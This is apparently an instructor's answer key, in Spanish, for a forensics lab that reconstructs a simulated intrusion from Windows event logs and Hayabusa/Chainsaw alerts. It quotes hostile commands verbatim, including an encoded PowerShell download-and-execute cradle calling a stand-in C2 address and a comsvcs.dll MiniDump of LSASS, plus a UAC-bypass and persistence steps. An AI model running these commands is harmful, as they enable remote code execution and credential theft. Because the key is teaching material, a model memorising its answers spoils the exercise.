# Solucionario · Laboratorio 14 (no incluir en lab-14.zip)

**0. Comprobación previa.** `sha256sum -c SHA256SUMS.txt` da OK. Hayabusa tiene 158 alertas de todos los niveles, Chainsaw 30 detecciones en 24 eventos y el CSV de PowerShell 117 eventos.

**1. Alertas altas y críticas del 02/11 (Hayabusa), agrupadas por fase.** Si se incluye el nivel medio, se ve la historia completa:

| Fase | Hora UTC | Alerta (nivel) | Evento |
| --- | --- | --- | --- |
| Ejecución | 09:05:20 y 09:05:47 | Suspicious Encoded PowerShell Command Line (high) · Change PowerShell Policies to an Insecure Level (med) | 4688 |
| Ejecución | 09:05:21 y 09:05:48 | PowerShell Download and Execution Cradles (high) · Suspicious PowerShell Download (med) | 4104 |
| Instalación y evasión | 09:05:23 y 09:05:49 | Suspicious PowerShell Download (med) · Powershell Timestomp (med) | 4104 (s.ps1) |
| Reconocimiento | 09:20:12 | Security Privileges Enumeration Via Whoami.EXE (high) | 4688 |
| Reconocimiento | 09:21:30 y 09:33:02-03 | Suspicious Group And Account Reconnaissance Activity Using Net.EXE (med) | 4688 (net y net1) |
| Reconocimiento | 09:39:48 y 09:40:53 | Potential Recon Activity Via Nltest.EXE (med) | 4688 |
| Acceso a credenciales | **10:15:33** | **Process Memory Dump Via Comsvcs.DLL (crit)** | 4688 |

- **Lo que se repite:** cada alerta de ejecución aparece **dos veces**, una por cada doble clic de Lucía.
- **Lo que no salta:** la ejecución del implante (09:05:58) y la clave Run (09:06:02) no tienen alerta de nivel medio o superior. Son las dos reglas propias que Clara tuvo que escribir.
- **Fuera del 02/11:** rclone (03/11 02:05:41 y 03:02:17, high), WinRM → `tr.exe` (04/11 02:33:14, med) y el borrado de instantáneas (02:33:40, high).
- **Falsos positivos que descartar:**
  - el inventario de Sistemas del 29/10 (`-ExecutionPolicy Bypass`, SYSTEM, desde NETLOGON);
  - el CSIRT el 04/11 a partir de las 11:15 (`whoami /groups`, `quser`, `tasklist`).

**2. Chainsaw frente a Hayabusa.**
- **Coinciden:** detectan lo esencial (PowerShell codificado, cuna de descarga, whoami, net, comsvcs, rclone, WinRM y borrado de instantáneas).
- **Diferencias:**
  - Chainsaw **no** muestra *Powershell Timestomp*, *Potential Recon Activity Via Nltest.EXE* ni *Suspicious Tasklist Discovery Command*.
  - No tiene ninguna de las reglas propias e informativas de Hayabusa (*Proc Exec*, *PwSh Scriptblock*, inicios de sesión). Por eso son 30 detecciones frente a 158 alertas.
- **A qué se debe:**
  - **Conjuntos de reglas distintos:** Hayabusa usa su paquete de reglas del 09/11 (Sigma más reglas propias) y Chainsaw, una copia local de SigmaHQ de junio de 2025.
  - **Reglas no cargadas:** Chainsaw avisa de que no cargó 812 reglas, las que usan modificadores o campos que su versión no admite.
  - **Mapeos de campos diferentes.**
- **Lección:** pasar las dos herramientas y no tomar la ausencia de alerta como prueba de nada.

**3. Primer 4104 y su 400.**
- **El 400** del canal Windows PowerShell, 02/11 **09:05:21.01**: `HostApplication` = `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -w hidden -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIAMwAvAHMALgBwAHMAMQAnACkA`.
- **El 4104** de las **09:05:21.44** (nivel Advertencia, PID 6112).
- **Decodificación:** Base64 → UTF-16LE (`[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))`, o en CyberChef *From Base64* + *Decode text* UTF-16LE). Resultado: `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/s.ps1')`.
- **Qué hace:** descarga en memoria **`s.ps1`** de **http://198.51.100.23** (la IP del C2) y la ejecuta sin escribirla en disco.
- **El segundo doble clic:** genera la misma pareja a las 09:05:48 (PID 7020).

**4. Contenido de `s.ps1`.** Es el 4104 de las 09:05:23.09 (PID 6112, *1 of 1*). El 4104 contiguo con `{ exit }` es un bloque anidado del propio script, que PowerShell registra aparte con su propio `ScriptBlockId`. Pasos:
1. Comprueba si existe `C:\ProgramData\EdgeUpdate\msedgeupdate.exe` y, si existe, termina.
2. Espera 24 s (`Start-Sleep`).
3. Crea la carpeta `C:\ProgramData\EdgeUpdate` (09:05:47.98 según los 4103 y la `$MFT`).
4. Descarga `http://198.51.100.23/u/eu.bin` como `msedgeupdate.exe` (09:05:48).
5. **Timestomping:** pone creación, modificación y acceso a **2023-06-14 10:22:31 UTC** (09:05:49).
6. Espera 8 s y **lanza** el implante oculto (`Start-Process`, 09:05:58).
7. Espera 4 s y crea **`HKCU\...\Run\EdgeUpdateCore`** = `"C:\ProgramData\EdgeUpdate\msedgeupdate.exe"` (09:06:02).

Las horas de cada paso salen de los **4103** (registro de módulos), que llevan los parámetros reales: `Start-Sleep 24`, `New-Item`, `Get-Item`, `Start-Process` y `Set-ItemProperty`. Coinciden con la `$MFT`, el diario, el Prefetch y la clave Run de laboratorios anteriores. El orden real es ejecución y luego persistencia.

**El segundo PowerShell (7020).**
- Descarga y ejecuta el mismo `s.ps1` (09:05:49.77).
- Sus 4103 terminan en `Test-Path` y su motor se para a las 09:05:50 (403): el fichero ya existía desde las 09:05:48 y el script salió.
- Por eso solo hay **un** implante.

**5. Proceso padre.**
- **El padre es `C:\Windows\explorer.exe`** (4688 de las 09:05:20 y 09:05:47, PID padre 0x1474 = 5236, el Explorador de la sesión de lferrer), con token limitado (`%%1938`) e integridad media.
- **Qué significa:** nadie abrió una consola. La usuaria hizo **doble clic en un fichero** que lanzaba PowerShell con esos argumentos, dos veces.
- **Encaje con otros laboratorios:** `Temp1_FRA-2026-1187.zip\FRA-2026-1187.pdf.lnk` se extrajo a las 09:05:18 (laboratorio 4). Es un **LNK disfrazado de PDF** dentro de un ZIP descargado (capítulos 15-17).

**6. Reconocimiento** (todos con padre `msedgeupdate.exe`, PID 3288; el implante lanza los comandos directamente, sin `cmd.exe`):

| Hora | Comando | Qué buscaba |
| --- | --- | --- |
| 09:20:12 | `whoami /all` | Su usuario, grupos (Administradores locales) y privilegios |
| 09:21:30 | `net group "domain admins" /domain` | Quiénes son administradores del dominio (adm-jsoler, entre otros) |
| 09:27:44 | `net view \\FS01` | Recursos compartidos del servidor de ficheros |
| 09:33:02 | `net user adm-jsoler /domain` | Detalles de la cuenta objetivo: grupos, último inicio y caducidad de la contraseña |
| 09:39:48 | `nltest /dclist:meridiano.local` | Controladores de dominio |
| 09:40:53 | `nltest /domain_trusts /all_trusts` | Relaciones de confianza con otros dominios |

`net.exe` lanza `net1.exe` con los mismos argumentos (09:21:30, 09:27:45 y 09:33:03).

**7. Volcado de LSASS.**
- **10:15:31:** `C:\Windows\system32\DllHost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}`, con token **completo** (`%%1937`) e integridad **alta**. Es el objeto COM CMSTPLUA, una **elevación sin aviso de UAC** muy conocida, posible porque lferrer es administradora local. Ninguna de las dos herramientas la detecta: las reglas Sigma de esta técnica miran la línea de comandos del padre, que el evento 4688 no tiene (Sysmon sí).
- **10:15:33:** el hijo de ese `dllhost.exe` es `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\Public\l.dmp full`, también elevado.
- **Qué hace:** llama a la función `MiniDump` de `comsvcs.dll` sobre el **PID 712**, que es **lsass.exe** (el mismo PID escucha en el puerto 49664 en el `netstat` del laboratorio 3: el proceso no cambió porque el equipo no se reinició), y guarda el volcado completo en **`C:\Users\Public\l.dmp`**. Son los 54.113.433 bytes de la `$MFT`, el diario y SRUM.

**8. Apariciones de 198.51.100.23.**
- **En PowerShell:** los dos 4104 de la cuna de descarga (09:05:21 y 09:05:48), los dos 4104 de `s.ps1` (09:05:23 y 09:05:49, con la URL `http://198.51.100.23/u/eu.bin`) y los dos 4103 de `Invoke-Expression` (09:05:23 y 09:05:49).
- **En Hayabusa:** las alertas y los *PwSh Scriptblock* de esos mismos eventos. **En Chainsaw:** sus detecciones de 4104.
- **Dónde no aparece:** **en ningún 4688 ni en el 400**, porque ahí la URL va en Base64 sobre UTF-16LE.
- **Lección:** una búsqueda de texto (`chainsaw search`, `Select-String`) sobre la línea de comandos no la encuentra. Hay que decodificar o buscar también la forma codificada (por ejemplo, `MQA5ADgALgA1ADEA`, que es `198.51` en UTF-16LE y Base64, con la alineación adecuada).

**Para profundizar (respuesta esperada).**
- **Con la configuración por defecto no se puede escribir:**
  - el 4688 da la ejecución desde `C:\ProgramData\...`;
  - Windows no registra ni la creación del fichero ni el cambio en la clave Run.
- **Fuentes necesarias:**
  - **Sysmon** (11 FileCreate, con `TargetFilename|startswith: C:\ProgramData\` y extensión `.exe`; 13 RegistryEvent SetValue, con `TargetObject|contains: \CurrentVersion\Run\`), correlacionados por imagen o con una regla de correlación de Sigma;
  - o auditoría de objetos del registro (4657) con una SACL sobre la clave Run.
- **Con lo que había en Meridiano:** el 4103 `Set-ItemProperty` con `Path` en `...\CurrentVersion\Run` y `Value` en `C:\ProgramData\` sirve como sustituto **solo** si la persistencia se hace desde PowerShell.
